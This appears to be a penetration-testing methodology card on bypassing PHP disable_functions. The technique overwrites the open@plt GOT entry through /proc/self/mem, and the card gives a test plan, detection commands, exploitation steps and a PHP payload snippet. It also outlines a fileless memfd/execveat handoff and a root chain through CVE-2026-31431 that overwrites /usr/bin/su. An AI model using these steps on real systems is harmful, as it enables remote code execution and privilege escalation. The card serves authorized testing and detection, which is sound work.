# disable_functions Bypass via /proc/self/mem

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-via-mem.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-via-mem.md)

> A build-dependent x86-64 Linux technique that rewrites PHP's in-process open@plt GOT slot with the address of system via /proc/self/mem, so a later readfile() silently executes system() despite disable_functions.

## Fire when you see (fingerprints)
- PHP with restrictive disable_functions but code-exec available (webshell/eval)
- x86-64 Linux, kernel >= 2.6.39
- PHP-CGI or PHP-FPM SAPI (mod_php often lacks the required /proc access)
- Writable /proc/self/mem, readable /proc/self/maps
- open_basedir=Off or access to /lib and /proc paths
- Non-PIE / partial-RELRO ELF layout with resolvable GOT slot


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* on an in-scope controlled host confirm you hold a PHP code-exec primitive with restrictive `disable_functions`, x86-64 Linux, kernel ≥ 2.6.39, PHP-CGI/PHP-FPM SAPI (NOT mod_php), writable `/proc/self/mem` + readable `/proc/self/maps` — check `php_uname('a')` contains `x86_64` and `php_uname('r')` ≥ 2.6.39 · *expect:* all hold · *→* pass: P1 · fail: PIE / full-RELRO / container / SELinux-AppArmor / mod_php breaks it → class not present, stop.
- [P0.2] proxy on; operator-fires; snapshot the exact PHP build (phpinfo) + libc path — this is the most build-fragile card, log everything.

**P1 · Surface mapping**
- [P1.1] single surface: the worker's in-process GOT — the `open@plt` slot in `/proc/self/exe`, resolvable against the loaded `libc-*.so` from `/proc/self/maps`; confirm non-PIE / partial-RELRO so the slot is writable.

**P2 · Detection probes**
- [P2.1] *do:* `readfile('/proc/self/maps')`, grep `libc` · *expect:* a `/lib/.../libc-<ver>.so r-xp` line = libc path/version located · *→* pass: P2.2 · fail: maps unreadable → stop.
- [P2.2] *do:* resolve the `open` R_X86_64_JUMP_SLOT offset from `/proc/self/exe` and the `system`/`open` symbol offsets from libc (objdump -R / readelf -s, or the Payloads `parseelf()`) · *expect:* non-zero `open@plt` offset + both libc offsets resolved · *→* pass: P3 · fail: full RELRO / PIE / parser mismatch → refute for this build, stop.

**P3 · Confirmation**
- [P3.1] *do:* the deterministic confirm (Beched script, Payloads block) — compute `system_addr = open_addr − open_offset + system_offset`, open `/proc/self/mem` writable, fseek `open@plt`, fwrite packed `system_addr`, then `readfile('/usr/bin/id')` · *expect:* script prints `[+] Address written. Executing cmd` then `uid=...` — `readfile` now dispatches `system('/usr/bin/id')` · *→* pass: P4 · floor: the memory write can crash the worker — CONTROLLED target only, single attempt, expect a possible worker respawn, never at volume.

**P4 · Exploitation ladder**
- [P4.1] *do:* native command exec via the rewritten slot — `readfile('/usr/bin/id')` / one benign command · *expect:* OS output despite disable_functions = full RCE as the worker · floor: benign command only, stop at proof.
- [P4.2] *do:* (fileless follow-on, CONTROLLED target) `memfd_create('php-helper',0)` → `dup2(fd,197)` → write a benign marker helper ELF → `execveat(197,'',argv,NULL,AT_EMPTY_PATH)` · *expect:* in-memory helper runs without touching disk = fileless handoff demonstrated · floor: benign marker helper, no persistence, tear down.

**P5 · Escalation & chaining**
- [P5.1] modern variant — chain an engine-memory bug (legacy `Serializable` recursion UAF, Related `PHP Deserialization + Autoload Classes`) → arbitrary process-memory read → recover the resident native `system()` handler / self-resolving ROP (Related `ROP & JOP`) to defeat ASLR + varying builds without fixed offsets · pivot: when the fixed-offset parse (P2.2) fails on a hardened build.
- [P5.2] ⛔ root follow-on — keep the helper in memfd + Copy Fail (CVE-2026-31431) to overwrite page-cached `/usr/bin/su` so `su` runs as root. REFERENCE ONLY — overwrites a system binary / affects all users = destructive; never staged, study only. Name it as the chain's theoretical ceiling, do not execute.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: `/proc/self/maps` libc line, resolved offsets, Beched script output (`open@plt addr` / `system@plt addr` / `Address written`), before (`system` blocked) → after (`readfile('/usr/bin/id')` = `uid=...`), raw req/resp + screenshot; record exact PHP build + libc + kernel (fragility). Run the 8-gate. Severity = demonstrated ceiling: full RCE as the worker — NOT root unless an LPE rung actually fired (it is reference-only here).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "full RELRO — open@plt not writable on this build") + evidence ref + exact PHP/libc/kernel to this card's Live results and engagement memory; refutations first-class — this card refutes fast on modern builds, log it to save the next session.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** after the Beched script rewrites the `open@plt` slot (`system_addr = open_addr − open_offset + system_offset`), `readfile('/usr/bin/id')` returns `uid=…` — the native `system('/usr/bin/id')` dispatched despite disable_functions — WHILE a baseline `system('id')` stays blocked. Deterministic script markers: `[*] open@plt addr: 0x…` → `[*] system@plt addr: 0x…` → `[+] Address written. Executing cmd` → `uid=`. The `[-] Failed`/die strings (no writable `/proc/self/mem`, full-RELRO, parser mismatch) are the negative. An OOB token confirms a blind command.
- **Success shapes:** Linux x86-64 command output — `uid=`/`gid=` from `/usr/bin/id`, `hostname`. Build-locked PoC — Windows / non-x86-64 / PIE / full-RELRO / mod_php is refute-for-this-build, not a failed oracle. The modern variant (engine-memory arbitrary-read → resident `system()` handler) lands the same command-output signal.
- **Benign proof (floor):** one benign `readfile('/usr/bin/id')`; the memory write can crash the worker → CONTROLLED target only, single attempt, expect a possible worker respawn, never at volume. The fileless memfd follow-on uses a benign marker helper only, no persistence, tear down. The Copy Fail (CVE-2026-31431) `/usr/bin/su` root rung is ⛔ reference-only — studied, never executed.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — native OS command exec as the worker defeating disable_functions; NOT root unless an LPE rung actually fired (reference-only here). Precondition (x86-64 Linux ≥2.6.39, non-PIE/partial-RELRO, writable `/proc/self/mem`, PHP-CGI/FPM SAPI) recorded separately — build-fragile.
- **Fallback:** clean deterministic oracle (command output + script address markers vs baseline blocked; OOB for blind).

**Dedup:** per-input · key = the PHP-exec foothold + the `/proc/self/mem` GOT-overwrite primitive on host+exact build (PHP+libc+kernel) (each distinct disable_functions-bypass mechanism/foothold is its own finding) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- php -r 'readfile("/proc/self/maps");' | grep libc  -> locate libc path/version
- objdump -R /usr/bin/php | grep '\sopen$'  -> find open R_X86_64_JUMP_SLOT offset
- readelf -s libc...so | egrep '\s(system|open)@@'  -> get system/open symbol offsets
- Check php_uname('a') for x86_64 and php_uname('r') for kernel >= 2.6.39


## Exploitation
- Parse /proc/self/exe ELF to find open@plt GOT offset
- Read current open address from /proc/self/mem, subtract open symbol offset to compute libc base
- Compute system address = libc_base + system_offset
- Open /proc/self/mem writable, fseek to open@plt offset, fwrite packed system address
- Call readfile('/usr/bin/id') which now dispatches to system('/usr/bin/id')


## Escalation
- Modern variant: engine-memory bug (legacy Serializable recursion UAF) -> arbitrary process-memory read -> recover resident native system() handler and call directly even when PHP name removed
- Self-resolving ROP: leak code pointer, walk to ELF base, parse in-memory image, forge HashTable/array-destruction metadata as control-transfer -> ROP -> mark buffer executable -> PIC launcher (defeats ASLR / varying builds)
- Fileless handoff: memfd_create('php-helper',0) -> dup2(fd,197) -> write helper ELF -> execveat(197,'',argv,NULL,AT_EMPTY_PATH); fd 197 persists across execve
- Root follow-on: keep helper in memfd, use Copy Fail (CVE-2026-31431) to overwrite page-cached /usr/bin/su so running su executes attacker code as root


## Bypasses
- Bypasses disable_functions by calling native system handler without the PHP-visible function name
- Bypasses open_basedir when required paths are reachable


## Payloads
```
$open_php = parseelf('/proc/self/exe', true); // open@plt offset
$mem=fopen('/proc/self/mem','wb'); fseek($mem,$open_php); fwrite($mem, packlli($system_addr));
readfile('/usr/bin/id'); // now runs system('/usr/bin/id')
memfd_create('php-helper',0); dup2(fd,197); execveat(197,'',argv,NULL,AT_EMPTY_PATH)
```


## Tools
- beched/php_disable_functions_bypass
- objdump, readelf
- Frida/manual memory parsing (modern variant)


## Notes
- Highly build-dependent; modern kernels, PIE/full RELRO, containers, SELinux/AppArmor, or different SAPI break it
- README '2.98' kernel note is a typo for 2.6.39
- Original by Beched (RDot.Org); modern full-chain from Calif wp2root write-up
- Detection/hunt signals: web/PHP workers opening /proc/self/mem, memfd_create, dup2 pinning high FD 197, execveat AT_EMPTY_PATH, setuid binary exec from web worker


## Related
- PHP Deserialization + Autoload Classes
- ROP & JOP
- Copy Fail AF_ALG splice page-cache overwrite CVE-2026-31431
